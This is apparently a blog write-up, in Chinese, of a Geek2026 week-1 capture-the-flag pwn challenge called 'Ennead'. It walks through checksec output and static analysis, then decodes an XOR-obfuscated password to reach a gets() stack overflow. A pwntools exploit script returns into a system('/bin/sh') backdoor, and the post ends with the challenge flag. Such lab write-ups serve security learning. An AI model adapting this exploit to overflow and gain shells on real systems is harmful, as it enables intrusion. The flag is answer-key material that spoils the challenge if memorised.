---
title: "Ennead"
date: 2026-12-20
weight: 2
tags:
  - "Geek2026"
  - "Pwn"
  - "week1"
  - "简单"
  - "ret2text"
link: https://www.ctfplus.cn/problem-detail/2130585365499613184/description?problemBankId=2130585360722300928
---
1. 使用`DIE`打开文件，可知其架构为`AMD64`，未加壳；
2. 使用`checksec`检查保护，开启了`NX`，未开启`PIE`和`Stack Canary`，`RELRO`部分开启；
	<img src="img-01.png" alt="" loading="lazy">
3. 静态分析：
	1. `main`函数：打印横幅和四个选项，而后根据输入不同跳转到不同函数；
	2. 选项`2`跳转到的`swipe_card`函数有输入但是存在长度检查，不具备栈溢出条件；
	3. 隐藏选项`9`跳转到的`hidden_maint`函数有输入和长度检查，但是限制长度（`32`）大于缓冲区大小（`4`），具备栈溢出条件；
	4. 观察到`hidden_maint`中缓冲区位于`rbp+0x20`处，限制长度（`32`，即`0x20`）无法覆盖到返回地址，栈溢出不可行；
	5. `emergency_unlock`函数有一个大小为`64`的缓冲区，而`gets`无输入长度限制，满足栈溢出条件；
	6. 进入`emergency_unlock`函数的前置条件是`hidden_maint`的输入通过`check_pass`验证（输入内容为`enc_pass`数组逐字节异或后的内容）；
	7. 在函数列表找到`back_door`后门函数，`return`了`system("/bin/sh")`，是真后门；
4. 前置处理：
	1. `main`函数时，显示完目录后输入`9\n`进入`hidden_maint`函数；
	2. `hidden_maint`函数中，输入正确密钥；
	3. 解密脚本：
		```python
		dec_pass = ""  
		enc_pass = [0x7a, 0x03, 0x5e, 0x59, 0x43, 0x04, 0x59, 0x03, 0x59, 0x54, 0x04, 0x1a, 0x64, 0x04, 0x54, 0x45, 0x04, 0x43]  
		for i in range(18):  
		    dec_pass += chr(enc_pass[i] ^ 0x37)  
		dec_pass += chr(0)
		```
	4. `emergency_unlock`函数中，输入`payload`；
5. 构造`payload`：
	1. 计算`offset`：缓冲区位于`rbp-0x40`，则`offset = 0x40 + 0x08`；
	2. 确定地址：
		- `backdoor_addr = 0x401853`；
		- `ret_addr = 0x40101a`；
	3. `payload = offset * b'A' + ret_addr + backdoor_addr`；
6. 编写`exp`：
	```python
	from pwn import *  
	  
	context.arch = 'amd64'  
	context.log_level = 'debug'  
	context.os = 'linux'  
	  
	io = process('./chall')  
	# io = remote('')  
	  
	io.sendlineafter(b'> ', b'9')  
	  
	# 进入hidden_maint()  
	# 解密  
	dec_pass = ""  
	enc_pass = [0x7a, 0x03, 0x5e, 0x59, 0x43, 0x04, 0x59, 0x03, 0x59, 0x54, 0x04, 0x1a, 0x64, 0x04, 0x54, 0x45, 0x04, 0x43]  
	for i in range(18):  
	    dec_pass += chr(enc_pass[i] ^ 0x37)  
	dec_pass += chr(0)  
	  
	# 通过checkpass()验证  
	io.sendlineafter(b'password> ', dec_pass.encode())  
	  
	# 进入emergency_unlock()  
	offset = 0x40 + 0x08  
	padding = b'A' * offset  
	backdoor_addr = 0x401853  
	ret_addr = 0x40101a  
	  
	# 构造payload  
	payload = padding + p64(ret_addr) + p64(backdoor_addr)  
	  
	io.sendlineafter(b'code> ', payload)  
	io.interactive()
	```
- 拿到`shell`，获得`flag`：`SYC{b9eb4feb-1cff-436a-b120-6b4fbf2bc5a9}`
	<img src="img-02.png" alt="" loading="lazy">